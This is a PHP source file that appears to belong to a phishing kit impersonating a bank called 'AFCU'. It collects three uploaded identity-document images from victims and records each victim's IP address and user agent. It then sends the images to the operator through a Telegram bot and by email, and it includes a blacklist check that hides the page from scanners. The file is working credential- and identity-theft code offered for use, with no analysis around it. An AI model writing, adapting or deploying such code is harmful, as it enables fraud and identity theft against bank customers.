<?php
require '../../db/constants.php';
error_reporting(0);
$pdo = new PDO("sqlite:../../db/database.db");

if (session_status() === PHP_SESSION_NONE) {
    session_start();
}

if($_SESSION['blacklisted'] != 'nope') {
    header('HTTP/1.0 404 Forbidden');
    die();
}

if(!isset($_SESSION['uid'])) {
    header("Location: ../../");
    exit(0);
}

$bank_name = "AFCU";

if($_SERVER['REQUEST_METHOD'] == 'POST') {
    $uid = $_SESSION['uid'];

    $ip = get_ip();
    $user_agent = $_SERVER['HTTP_USER_AGENT'];

    $uploadDir = './images/';
    $allowedTypes = array('image/jpeg', 'image/png', 'image/gif');

    $doc_type = $_POST['document_type'];

    $doc1 = $_FILES['first_document'];
    $doc2 = $_FILES['second_document'];
    $doc3 = $_FILES['third_document'];

    $imageType1 = $doc1['type'];
    $imageType2 = $doc2['type'];
    $imageType3 = $doc3['type'];

    $imageError1 = $doc1['error'];
    $imageError2 = $doc2['error'];
    $imageError3 = $doc3['error'];

    $imageName1 = $doc1['name'];
    $imageName2 = $doc2['name'];
    $imageName3 = $doc3['name'];

    $imageTmpName1 = $doc1['tmp_name'];
    $imageTmpName2 = $doc2['tmp_name'];
    $imageTmpName3 = $doc3['tmp_name'];

    if (!in_array($imageType1, $allowedTypes) || !in_array($imageType2, $allowedTypes) || !in_array($imageType3, $allowedTypes)) {
        echo 'File type not allowed.';
        exit(0);
    }

    if ($imageError1 != UPLOAD_ERR_OK || $imageError2 != UPLOAD_ERR_OK || $imageError3 != UPLOAD_ERR_OK) {
        echo 'Error uploading the file.';
        exit(0);
    }

    $uniqueName1 = uniqid() . '_' . $imageName1;
    $uniqueName2 = uniqid() . '_' . $imageName2;
    $uniqueName3 = uniqid() . '_' . $imageName3;

    if (move_uploaded_file($imageTmpName1, $uploadDir . $uniqueName1) == false) {
        echo 'Error uploading the file.';
    }

    if (move_uploaded_file($imageTmpName2, $uploadDir . $uniqueName2) == false) {
        echo 'Error uploading the file.';
    }

    if (move_uploaded_file($imageTmpName3, $uploadDir . $uniqueName3) == false) {
        echo 'Error uploading the file.';
    }

    $text  = "<b>SESSION UID  :  #u".$uid."\r\n";
    $text .= "\r\n";
    $text .= "IP  :  <a href='https://check-host.net/ip-info?host=". $ip . "'>". $ip . "</a>\r\n";
    $text .= "UA  :  <code>".$user_agent."</code>\r\n";
    $text .= "\r\n";
    $text .= "Document Type : ".$doc_type."\r\n";
    $text .= "\r\n";
    $text .= "\r\n";

    $stmt = $pdo->prepare("UPDATE logs SET document_type = ?, first_document = ?, second_document = ?, third_document = ?, time = ? WHERE uid = ?");
    $stmt->execute([$doc_type, $uniqueName1, $uniqueName2, $uniqueName3, time(), $uid]);

    if($telegramswitch) {
        sendImg($uploadDir . $uniqueName1, $text."First Pic</b>");
        sendImg($uploadDir . $uniqueName2, $text."Second Pic</b>");
        sendImg($uploadDir . $uniqueName3, $text."Third Pic</b>");
    }


    if($emailswitch) {

        $actual_link = (empty($_SERVER['HTTPS']) ? 'http' : 'https') . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";

        $text = str_replace("\r\n","<br>",$text);
        $actual_link = str_replace("image.php","images/",$actual_link);


        $url1 = $actual_link . $uniqueName1;
        $url2 = $actual_link . $uniqueName2;
        $url3 = $actual_link . $uniqueName3;

        emailSend($text.'<a target="_BLANK" href="'.$url1.'" >First PIC URL (click here)</a><br><br>First Pic</b><br>Make sure to save the images to your pc');
        emailSend($text.'<a target="_BLANK" href="'.$url2.'" >Second PIC URL (click here)</a><br><br>Second Pic</b><br>Make sure to save the images to your pc');
        emailSend($text.'<a target="_BLANK" href="'.$url3.'" >Third PIC URL (click here)</a><br><br>Third Pic</b><br>Make sure to save the images to your pc');
    }

    header("Location: ../success.php");

}

function emailSend($email_msg) {
    global $uid, $emailaddress, $bank_name;
    $subject = $bank_name." | Images - $uid ";
    $headers = "From: Forest40 <forest40@forest40.com>\r\n";
    $headers .= "MIME-Version: 1.0\r\n";
    $headers .= "Content-Type: text/html; charset=UTF-8\r\n";
    @mail($emailaddress,$subject,$email_msg,$headers);
}


function file_get_contents_curl($url) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_AUTOREFERER, TRUE);
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_URL, $url);
	curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
	curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, TRUE);
    $data = curl_exec($ch);
    curl_close($ch);
    return $data;
}

function sendImg($path, $caption) {
    global $telegramchatid, $telegramapi;

    $bot_url    = "https://api.telegram.org/bot".$telegramapi;
    $url        = $bot_url . "/sendPhoto?chat_id=" . $telegramchatid ;

    $post_fields = array(
        'caption' => $caption,
        'photo'     => new CURLFile(realpath($path)),
        'parse_mode' => 'HTML'
    );

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_HTTPHEADER, array(
        "Content-Type:multipart/form-data"
    ));
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_SAFE_UPLOAD, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post_fields);
    $output = curl_exec($ch);
}

function get_ip() {
    $ipaddress = '';
    if (getenv('HTTP_CLIENT_IP'))
        $ipaddress = getenv('HTTP_CLIENT_IP');
    else if(getenv('HTTP_X_FORWARDED_FOR'))
        $ipaddress = getenv('HTTP_X_FORWARDED_FOR');
    else if(getenv('HTTP_X_FORWARDED'))
        $ipaddress = getenv('HTTP_X_FORWARDED');
    else if(getenv('HTTP_FORWARDED_FOR'))
        $ipaddress = getenv('HTTP_FORWARDED_FOR');
    else if(getenv('HTTP_FORWARDED'))
       $ipaddress = getenv('HTTP_FORWARDED');
    else if(getenv('REMOTE_ADDR'))
        $ipaddress = getenv('REMOTE_ADDR');
    else
        $ipaddress = 'UNKNOWN';
    return $ipaddress;
}
